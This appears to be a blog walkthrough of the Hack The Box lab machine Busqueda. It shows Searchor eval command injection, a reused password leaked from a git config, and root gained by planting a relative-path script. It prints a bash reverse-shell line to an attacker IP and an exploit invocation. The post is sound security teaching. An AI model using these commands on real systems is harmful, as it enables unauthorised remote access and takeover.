---
title: "Hackthebox Busqueda Walkthrough"
description: "Hackthebox Busqueda Walkthrough"
date: 2026-12-06 13:11:52 +0530
categories: [Walkthrough]
tags: [hackthebox,Busqueda,Walkthrough,Linux]
image :
    path : /assets/img/busqueda/banner.png
---

- Busqueda is a Linux Easy Level Machine . a Flask search site uses a vulnerable Searchor library for command injection , a leftover git config leaks a reused password , and a root-run checkup script that calls a relative-path script gives root .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- nmap shows ssh and http redirecting to `searcher.htb` , so i add it to hosts . the site is a "Searcher" app that builds search URLs , powered by the Python `Searchor` library , version 2.4.0 .

![](/assets/img/busqueda/20260104214118.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- Searchor `2.4.0` passes user input into an `eval()` , so it's a trivial command injection ( `CVE-2023-43364` ) . there's a ready exploit that fires a reverse shell .

```
$ ./exploit.sh http://searcher.htb/ 10.10.14.50
svc@busqueda:~$ whoami
svc
svc@busqueda:~$ cat user.txt
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- the web app is a git repo . `.git/config` has credentials for an internal Gitea .

```
svc@busqueda:/var/www/app/.git$ cat config
url = http://cody:jh1usoih2bkjaspwe92@gitea.searcher.htb/cody/Searcher_site.git
```

![](/assets/img/busqueda/20260104220244.png)
![](/assets/img/busqueda/20260104220251.png)

- that password is reused for svc , which lets me run `sudo -l` .

```
svc@busqueda:~$ sudo -l
    (root) /usr/bin/python3 /opt/scripts/system-checkup.py *
```

- the script has three actions . `docker-inspect` lets me pass an arbitrary format string , which i use to dump the gitea container's environment and config , confirming database passwords and layout .

![](/assets/img/busqueda/20260104221644.png)
![](/assets/img/busqueda/20260104222022.png)
![](/assets/img/busqueda/20260104222012.png)

```
svc@busqueda:~$ sudo python3 /opt/scripts/system-checkup.py docker-inspect '{{json .Config}}' gitea
```

- the real win is `full-checkup` : it executes `./full-checkup.sh` from the current working directory . since i can control my cwd , i drop my own `full-checkup.sh` and run the sudo script from there .

![](/assets/img/busqueda/20260104222047.png)
![](/assets/img/busqueda/20260104222238.png)

```
$ cat full-checkup.sh
#!/bin/bash
bash -i >& /dev/tcp/10.10.14.50/2323 0>&1

svc@busqueda:~$ cd /tmp && sudo python3 /opt/scripts/system-checkup.py full-checkup
# id
uid=0(root)
```

- Busqueda done . Searchor command injection , a reused git password , and a relative-path script run as root for the final step .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
